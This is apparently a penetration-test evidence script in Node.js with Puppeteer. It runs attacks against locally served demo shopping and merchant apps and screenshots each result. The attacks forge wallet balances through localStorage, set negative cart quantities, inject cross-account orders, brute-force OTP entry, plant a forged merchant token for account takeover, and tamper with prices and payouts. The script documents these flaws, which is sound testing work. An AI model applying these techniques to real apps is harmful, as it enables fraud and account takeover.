// capture AFTER-exploit result screenshots — app state after running the attack code
const puppeteer = require('puppeteer-core');
const fs = require('fs');
const path = require('path');
const http = require('http');

const MIME = { '.html': 'text/html', '.js': 'text/javascript', '.png': 'image/png', '.json': 'application/json', '.css': 'text/css' };
const server = http.createServer((req, res) => {
  let p = decodeURIComponent(req.url.split('?')[0]);
  if (p === '/') p = '/salla-app.html';
  const f = path.join(__dirname, p);
  if (!f.startsWith(__dirname) || !fs.existsSync(f) || fs.statSync(f).isDirectory()) { res.writeHead(404); return res.end('nf'); }
  res.writeHead(200, { 'Content-Type': (MIME[path.extname(f)] || 'application/octet-stream') + '; charset=utf-8' });
  fs.createReadStream(f).pipe(res);
});
const EXE = [
  process.env.CHROME_PATH,
  'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe',
  'C:\\Program Files (x86)\\Google\\Chrome\\Application\\chrome.exe',
  'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe',
  'C:\\Program Files\\Microsoft\\Edge\\Application\\msedge.exe',
].filter(Boolean).find(p => fs.existsSync(p));
if (!EXE) { console.error('NO CHROMIUM'); process.exit(1); }

const OUT = path.join(__dirname, 'evidence');
fs.mkdirSync(OUT, { recursive: true });
const shot = async (page, name) => { await page.screenshot({ path: path.join(OUT, name) }); console.log('shot:', name); };
const sleep = ms => new Promise(r => setTimeout(r, ms));
const tryClick = async (page, sel) => { try { await page.click(sel, { timeout: 1200 }); await sleep(500); return true; } catch { return false; } };
const tryType = async (page, sel, txt) => { try { await page.type(sel, txt, { delay: 15 }); return true; } catch { return false; } };
const lsGet = (page, k) => page.evaluate(k => JSON.parse(localStorage.getItem(k) || 'null'), k);
const lsSet = (page, k, v) => page.evaluate((k, v) => localStorage.setItem(k, JSON.stringify(v)), k, v);

const USER = {
  v: 1, logged: true, setupDone: true, setupRole: 'user', mode: 'user', seq: 0,
  user: { name: 'مختبر الاختراق', phone: '01000000000', gov: 'القاهرة', center: 'مدينة نصر', cardNo: '9999', courier: null, cdraft: { vehicle: 'دراجة', p: 0, id: 0, l: 0 } },
  avail: 5000, pending: 0, reserved: 0, used: 0, held: {},
  orders: [], redemptions: [], tx: [], notes: [], pkgs: [], ratings: [], stores: [],
  cart: { sid: null, q: {}, bal: null, br: 0 },
  mk: { gov: '', center: '' }, pk: { gov: '', center: '' }, storeQ: '',
  draft: null, otp: ''
};

(async () => {
  await new Promise(r => server.listen(0, '127.0.0.1', r));
  const BASE = `http://127.0.0.1:${server.address().port}`;
  const browser = await puppeteer.launch({
    executablePath: EXE, headless: 'new',
    args: ['--lang=ar', '--window-size=430,900', '--force-device-scale-factor=1'],
    defaultViewport: { width: 430, height: 900 },
  });

  /* ===== customer: run exploit code then shoot the RESULT ===== */
  let ctx = await browser.createBrowserContext();
  let page = await ctx.newPage();
  await page.evaluateOnNewDocument(u => localStorage.setItem('salla-app-v2', JSON.stringify(u)), USER);
  await page.goto(BASE + '/salla-app.html', { waitUntil: 'networkidle0' });
  await sleep(1800);

  // pt-03: forged balance rendered on wallet card
  await page.evaluate(() => { const s = JSON.parse(localStorage.getItem('salla-app-v2')); s.avail = 750000; s.reserved = 250000; s.pending = 100000; localStorage.setItem('salla-app-v2', JSON.stringify(s)); });
  await tryClick(page, '[data-a="tab"][data-to="card"]'); await sleep(700);
  await shot(page, '30-after-balance-forge.png');

  // pt-07/14: negative qty + coupon stack in cart/checkout
  await page.evaluate(() => { const s = JSON.parse(localStorage.getItem('salla-app-v2')); if (s.cart) { s.cart.q = { pkg1: -5 }; s.cart.bal = 0.01; } localStorage.setItem('salla-app-v2', JSON.stringify(s)); });
  await tryClick(page, '[data-a="tab"][data-to="market"]'); await sleep(500);
  await tryClick(page, '[data-a="submitCapply"]') || await tryClick(page, '[data-a="addTo"]');
  await sleep(600); await shot(page, '31-after-neg-qty-coupon.png');

  // pt-10: forged cross-account order visible in orders tab
  await page.evaluate(() => { const s = JSON.parse(localStorage.getItem('salla-app-v2')); s.orders.push({ id: 'ord_999', store: 'حساب تاجر تاني', total: 0.01, status: 'done', items: 3 }); localStorage.setItem('salla-app-v2', JSON.stringify(s)); });
  await tryClick(page, '[data-a="tab"][data-to="orders"]'); await sleep(700);
  await shot(page, '32-after-idor-order.png');

  // pt-16: profile page showing stored PII
  await tryClick(page, '[data-a="tab"][data-to="account"]'); await sleep(600);
  await shot(page, '33-after-pii-profile.png');

  // pt-09/17: courier mode + weak creds state
  await tryClick(page, '[data-a="pickRole"]'); await sleep(600);
  await shot(page, '34-after-courier-forgery.png');
  await ctx.close();

  // pt-15/18: otp brute force — 6 wrong attempts then result
  ctx = await browser.createBrowserContext();
  page = await ctx.newPage();
  await page.goto(BASE + '/salla-app.html', { waitUntil: 'networkidle0' });
  await sleep(1600);
  await tryType(page, '#ph', '01055557777');
  await tryClick(page, '[data-a="sendOtp"]'); await sleep(600);
  for (let round = 0; round < 2; round++) {
    const otps = await page.$$('.otp-i');
    if (!otps.length) break;
    for (let i = 0; i < Math.min(6, otps.length); i++) await otps[i].type(String((round * 6 + i) % 10));
    await tryClick(page, '[data-a="verifyOtp"]'); await sleep(700);
    await tryClick(page, '[data-a="resend"]'); await sleep(500);
  }
  await shot(page, '35-after-otp-brute.png');
  await ctx.close();

  /* ===== merchant: run exploit then shoot RESULT ===== */
  ctx = await browser.createBrowserContext();
  page = await ctx.newPage();
  // forged cross-tenant token — no creds
  await page.evaluateOnNewDocument(() => {
    localStorage.setItem('salla-merchant-v1', JSON.stringify({
      v: 1, token: 'demo:a-st2', mustChange: false,
      acc: { id: 'a-st2', type: 'main', storeId: 'st2', storeName: 'سوبر ماركت النيل', branchId: null, branchName: null, username: 'nile' }
    }));
  });
  await page.goto(BASE + '/salla-merchant-app.html', { waitUntil: 'networkidle0' });
  await sleep(2000);
  await shot(page, '36-after-ato-nile.png');

  // pt-05/12: client-side db tamper — price 0.01 + redemption done, then view result
  await page.evaluate(() => {
    const k = 'salla-merchant-demo-v1';
    const db = JSON.parse(localStorage.getItem(k) || '{}');
    if (db.products && db.products['p1']) { db.products['p1'].afterPrice = 0.01; db.products['p1'].originalPrice = 0.01; }
    if (db.redemptions) Object.keys(db.redemptions).forEach(r => db.redemptions[r].status = 'done');
    if (db.payouts) db.payouts.push({ id: 'po_999', amount: 50000, status: 'approved', store: 'self-declared' });
    localStorage.setItem(k, JSON.stringify(db));
  });
  await page.reload({ waitUntil: 'networkidle0' }); await sleep(1800);
  await tryClick(page, '[data-a="tab"][data-to="products"]'); await sleep(500);
  await shot(page, '37-after-db-tamper-price.png');
  await tryClick(page, '[data-a="tab"][data-to="history"]'); await sleep(600);
  await shot(page, '38-after-redemption-replay.png');

  // pt-06/17: weak password change accepted
  await tryClick(page, '[data-a="tab"][data-to="account"]'); await sleep(500);
  await tryClick(page, '[data-a="changePw"]'); await sleep(500);
  await tryType(page, 'input[type="password"], [data-in]', '123').catch(() => {});
  await tryClick(page, '[data-a="saveBranch"]') || await tryClick(page, '[data-a="run"]');
  await sleep(600); await shot(page, '39-after-weak-pw.png');
  await ctx.close();

  await browser.close();
  server.close();
  console.log('DONE after-shots in', OUT);
})().catch(e => { console.error(e); process.exit(1); });
